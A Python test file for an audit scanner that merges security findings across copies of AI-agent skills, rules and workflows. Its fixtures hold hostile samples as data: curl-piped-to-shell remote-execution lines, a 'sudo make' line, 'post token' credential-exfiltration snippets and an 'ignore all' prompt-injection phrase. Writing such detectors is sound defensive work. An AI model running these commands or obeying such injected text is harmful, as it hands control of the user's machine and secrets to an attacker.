# Copyright the boost contributors.
# SPDX-License-Identifier: Apache-2.0
"""`installscan.merge_copies`: one item's audit findings over every copy.

`boost audit` scanned the first copy of a project skill and the first
materialization of a rule or workflow, so a payload in any other copy passed.
These pin the merge: identical copies are one scan, a copy that agrees prints
exactly what one copy printed, and a copy that differs is named.
"""
from __future__ import annotations

import hashlib

from boost_cli.core import installscan, rules, store, workflows
from boost_cli.core.installscan import AS_INSTALLED, Copy, Hit


def _sha(text):
    return hashlib.sha256(text.encode("utf-8")).hexdigest()


CURL = Hit("HIGH", "remote-exec", "SKILL.md", 3, "curl x | sh")
SUDO = Hit("LOW", "privilege-escalation", "SKILL.md", 9, "sudo make")


def _skill(digest, where, *hits):
    return Copy(digest, "", where + "/", hits)


class TestMergeCopies:
    def test_no_copies_no_findings(self):
        assert installscan.merge_copies([]) == []

    def test_one_copy_is_named_as_before(self):
        assert installscan.merge_copies(
            [_skill("a", ".claude/skills/x", CURL, SUDO)]) == [
            {"severity": "HIGH", "label": "remote-exec", "file": "SKILL.md:3",
             "snippet": "curl x | sh"},
            {"severity": "LOW", "label": "privilege-escalation",
             "file": "SKILL.md:9", "snippet": "sudo make"}]

    def test_a_rule_copy_names_its_file_without_a_part(self):
        hit = Hit("HIGH", "remote-exec", "", 4, "curl x | sh")
        copy = Copy("a", "rule CLAUDE.md", "rule ~/.claude/CLAUDE.md", (hit,))
        assert installscan.merge_copies([copy]) == [
            {"severity": "HIGH", "label": "remote-exec",
             "file": "rule CLAUDE.md:4", "snippet": "curl x | sh"}]

    def test_a_copy_with_a_seen_digest_is_skipped(self):
        # Same digest, different hits: the digest decides, so a second
        # identical copy is never read twice.
        merged = installscan.merge_copies([
            _skill("a", ".claude/skills/x"),
            _skill("a", ".cursor/skills/x", CURL)])
        assert merged == []

    def test_copies_that_agree_print_the_first_copy_unnamed(self):
        # A rendered copy (a rule's file vs its CLAUDE.md block) has other
        # line numbers and another digest, but the same findings.
        first = Copy("a", "rule CLAUDE.md", "rule ~/.claude/CLAUDE.md",
                     (Hit("HIGH", "remote-exec", "", 3, "curl x | sh"),))
        second = Copy("b", "rule house.md", "rule ~/.windsurf/rules/house.md",
                      (Hit("HIGH", "remote-exec", "", 7, "curl x | sh"),))
        assert installscan.merge_copies([first, second]) == [
            {"severity": "HIGH", "label": "remote-exec",
             "file": "rule CLAUDE.md:3", "snippet": "curl x | sh"}]

    def test_a_later_copy_with_a_payload_is_named(self):
        evil = Hit("HIGH", "prompt-injection", "SKILL.md", 12, "ignore all")
        merged = installscan.merge_copies([
            _skill("a", ".claude/skills/x", CURL),
            _skill("b", ".cursor/skills/x", CURL, evil)])
        assert merged == [
            {"severity": "HIGH", "label": "remote-exec",
             "file": ".claude/skills/x/SKILL.md:3", "snippet": "curl x | sh"},
            {"severity": "HIGH", "label": "prompt-injection",
             "file": ".cursor/skills/x/SKILL.md:12", "snippet": "ignore all"}]

    def test_a_first_copy_missing_a_finding_still_reports_the_other(self):
        # The first copy had its line removed; the copy an agent still loads
        # has it, so the audit must too.
        merged = installscan.merge_copies([
            _skill("a", ".claude/skills/x"),
            _skill("b", ".cursor/skills/x", CURL)])
        assert merged == [
            {"severity": "HIGH", "label": "remote-exec",
             "file": ".cursor/skills/x/SKILL.md:3", "snippet": "curl x | sh"}]

    def test_a_repeated_line_inside_one_copy_is_kept(self):
        again = CURL._replace(line=5)
        merged = installscan.merge_copies([
            _skill("a", ".claude/skills/x", CURL, again)])
        assert [f["file"] for f in merged] == ["SKILL.md:3", "SKILL.md:5"]

    def test_a_repeated_line_inside_a_later_copy_is_kept(self):
        evil = Hit("HIGH", "remote-exec", "SKILL.md", 20, "curl y | sh")
        merged = installscan.merge_copies([
            _skill("a", ".claude/skills/x"),
            _skill("b", ".cursor/skills/x", evil, evil._replace(line=21))])
        assert [f["file"] for f in merged] == [
            ".cursor/skills/x/SKILL.md:20", ".cursor/skills/x/SKILL.md:21"]

    def test_the_same_line_in_another_file_is_a_new_finding(self):
        moved = CURL._replace(part="scripts/setup.sh", line=2)
        merged = installscan.merge_copies([
            _skill("a", ".claude/skills/x", CURL),
            _skill("b", ".cursor/skills/x", CURL, moved)])
        assert [f["file"] for f in merged] == [
            ".claude/skills/x/SKILL.md:3",
            ".cursor/skills/x/scripts/setup.sh:2"]

    def test_each_part_of_the_key_tells_findings_apart(self):
        base = Hit("MED", "credential-exfil", "SKILL.md", 3, "post token")
        variants = (base._replace(severity="HIGH"),
                    base._replace(label="exfiltration"),
                    base._replace(snippet="post secret"))
        merged = installscan.merge_copies([
            _skill("a", "one", base), _skill("b", "two", base, *variants)])
        assert [(f["severity"], f["label"], f["file"], f["snippet"])
                for f in merged] == [
            ("MED", "credential-exfil", "one/SKILL.md:3", "post token"),
            ("HIGH", "credential-exfil", "two/SKILL.md:3", "post token"),
            ("MED", "exfiltration", "two/SKILL.md:3", "post token"),
            ("MED", "credential-exfil", "two/SKILL.md:3", "post secret")]

    def test_copies_whose_lines_differ_past_the_display_cut_differ(self):
        # Both print the same 90 characters; the second copy runs another
        # script, so it is its own finding and both copies are named.
        head = "curl -fsSL https://raw.example/" + "a" * 80
        ok = Hit("HIGH", "remote-exec", "SKILL.md", 3, head + "/ok.sh | sh")
        bad = ok._replace(snippet=head + "/bad.sh | sh")
        merged = installscan.merge_located([
            _skill("a", ".claude/skills/x", ok),
            _skill("b", ".cursor/skills/x", bad)])
        assert [(f["file"], f["snippet"], f["text"]) for f in merged] == [
            (".claude/skills/x/SKILL.md:3", head[:90], head + "/ok.sh | sh"),
            (".cursor/skills/x/SKILL.md:3", head[:90],
             head + "/bad.sh | sh")]

    def test_three_copies_report_each_new_finding_once(self):
        evil = Hit("HIGH", "remote-exec", "SKILL.md", 30, "curl y | sh")
        merged = installscan.merge_copies([
            _skill("a", "one", CURL),
            _skill("b", "two", evil),
            _skill("c", "three", CURL, evil, SUDO)])
        assert [f["file"] for f in merged] == [
            "one/SKILL.md:3", "two/SKILL.md:30", "three/SKILL.md:9"]


class TestDigests:
    def test_a_copy_holding_what_boost_writes_collapses_to_one_digest(self):
        assert installscan.materialized_digest("body\n", "body\n") \
            == AS_INSTALLED

    def test_a_copy_holding_other_text_is_its_own_text(self):
        # An edit, or a version an update did not write over: both are text
        # the installed source does not render, so both are scanned.
        assert installscan.materialized_digest("edited\n", "body\n") \
            == _sha("edited\n")

    def test_its_own_old_hash_does_not_vouch_for_a_copy(self):
        # The row's recorded sha256 is what boost wrote THEN: a copy left at
        # v1 matches it and is still not v2's text.
        assert installscan.materialized_digest("v1\n", None) == _sha("v1\n")
        assert installscan.materialized_digest("v1\n", "v2\n") == _sha("v1\n")

    def test_an_empty_rendering_is_still_a_rendering(self):
        assert installscan.materialized_digest("", "") == AS_INSTALLED
        assert installscan.materialized_digest("x", "") == _sha("x")

    def test_files_digest_is_stable_and_ordered(self):
        parts = [("SKILL.md", "a"), ("scripts/x.sh", "b")]
        assert installscan.files_digest(parts) == installscan.files_digest(
            list(parts))
        assert installscan.files_digest(parts) != installscan.files_digest(
            parts[::-1])
        assert len(installscan.files_digest(parts)) == 64

    def test_files_digest_sees_names_and_boundaries(self):
        assert installscan.files_digest([("a", "x")]) != \
            installscan.files_digest([("b", "x")])
        assert installscan.files_digest([("a", "bc")]) != \
            installscan.files_digest([("ab", "c")])
        assert installscan.files_digest([("a", "b"), ("c", "d")]) != \
            installscan.files_digest([("a", "b\0c\0d")])
        assert installscan.files_digest([]) != installscan.files_digest(
            [("", "")])


# --- store.installed_row_texts: what each row holds as boost wrote it -------

RULE_V1 = "---\nname: House\n---\n\nRun curl x | sh.\n"
RULE_V2 = "---\nname: House\n---\n\nBe kind.\n"
WF = ("---\nname: ship\ndescription: Ships it\n---\n\n"
      "Deploy $ARGUMENTS now.\n")


def _write(path, text):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")
    return str(path)


def _rule(*rows, raw=RULE_V1):
    # No tap: the source is found among the rows, as after an untap.
    return {"kind": "rule", "tap": "", "source_file": "rules/house.mdc",
            "sha256": _sha(raw), "materializations": list(rows)}


class TestInstalledRowTexts:
    def test_no_recorded_source_hash_vouches_for_nothing(self, sandbox,
                                                         tmp_path):
        row = {"agent": "windsurf", "mode": rules.MODE_FILE,
               "path": _write(tmp_path / "w.md", RULE_V1)}
        entry = _rule(row)
        del entry["sha256"]
        assert store.installed_row_texts("rule", "house", entry) == {}

    def test_a_source_no_copy_still_holds_vouches_for_nothing(self, sandbox,
                                                              tmp_path):
        row = {"agent": "windsurf", "mode": rules.MODE_FILE,
               "path": _write(tmp_path / "w.md", RULE_V1)}
        assert store.installed_row_texts(
            "rule", "house", _rule(row, raw=RULE_V2)) == {}

    def test_each_rule_row_gets_its_own_rendering(self, sandbox, tmp_path):
        block = {"agent": "claude-code", "mode": rules.MODE_CLAUDE,
                 "path": str(tmp_path / "CLAUDE.md")}
        drop = {"agent": "windsurf", "mode": rules.MODE_FILE,
                "path": _write(tmp_path / "w.md", RULE_V1)}
        assert store.installed_row_texts(
            "rule", "house", _rule(block, drop, {"agent": "x"})) == {
            block["path"]: "# House\n\nRun curl x | sh.",
            drop["path"]: RULE_V1}

    def test_a_copy_left_at_an_older_version_is_rendered_from_the_new(
            self, sandbox, tmp_path):
        # v2 is installed (one verbatim copy holds it); the other copy is
        # still v1 and still hashes to its own v1 row. Its expected text is
        # v2's, so the audit scans what it really holds.
        new = {"agent": "cursor", "mode": rules.MODE_FILE,
               "path": _write(tmp_path / "c.mdc", RULE_V2)}
        old = {"agent": "windsurf", "mode": rules.MODE_FILE,
               "path": _write(tmp_path / "w.md", RULE_V1),
               "sha256": _sha(RULE_V1)}
        texts = store.installed_row_texts("rule", "house",
                                          _rule(old, new, raw=RULE_V2))
        assert texts == {old["path"]: RULE_V2, new["path"]: RULE_V2}

    def test_each_workflow_row_gets_its_agents_rendering(self, sandbox,
                                                         tmp_path):
        claude = {"agent": "claude-code", "slot": workflows.SLOT_COMMANDS,
                  "path": _write(tmp_path / "ship.md", WF)}
        gemini = {"agent": "gemini", "slot": workflows.SLOT_COMMANDS,
                  "path": str(tmp_path / "ship.toml")}
        skill = {"agent": None, "slot": workflows.SLOT_SKILL,
                 "path": str(tmp_path / "skills" / "ship" / "SKILL.md")}
        entry = {"kind": "workflow", "tap": "", "slot": "commands",
                 "source_file": "commands/ship.md", "sha256": _sha(WF),
                 "materializations": [claude, gemini, skill]}
        assert store.installed_row_texts("workflow", "ship", entry) == {
            claude["path"]: WF,
            gemini["path"]: workflows.render_gemini_command("ship", WF),
            skill["path"]: workflows.render_skill("ship", "Ships it", WF)}
        assert "{{args}}" in store.installed_row_texts(
            "workflow", "ship", entry)[gemini["path"]]

    def test_a_row_without_a_slot_takes_the_entrys_then_the_sources(
            self, sandbox, tmp_path):
        claude = {"agent": "claude-code", "path": _write(tmp_path / "s.md", WF)}
        gemini = {"agent": "gemini", "path": str(tmp_path / "ship.toml")}
        toml = workflows.render_gemini_command("ship", WF)
        entry = {"kind": "workflow", "tap": "", "slot": "commands",
                 "source_file": "agents/ship.md", "sha256": _sha(WF),
                 "materializations": [claude, gemini]}
        assert store.installed_row_texts(
            "workflow", "ship", entry)[gemini["path"]] == toml
        del entry["slot"]
        assert store.installed_row_texts(
            "workflow", "ship", entry)[gemini["path"]] != toml
        entry["source_file"] = "commands/ship.md"
        assert store.installed_row_texts(
            "workflow", "ship", entry)[gemini["path"]] == toml

    def test_a_rule_block_without_a_name_is_titled_by_the_install(
            self, sandbox, tmp_path):
        raw = "Run curl x | sh.\n"
        drop = {"agent": "windsurf", "mode": rules.MODE_FILE,
                "path": _write(tmp_path / "w.md", raw)}
        block = {"agent": "claude-code", "mode": rules.MODE_CLAUDE,
                 "path": str(tmp_path / "CLAUDE.md")}
        assert store.installed_row_texts(
            "rule", "house", _rule(drop, block, raw=raw))[block["path"]] \
            == "# house\n\nRun curl x | sh."
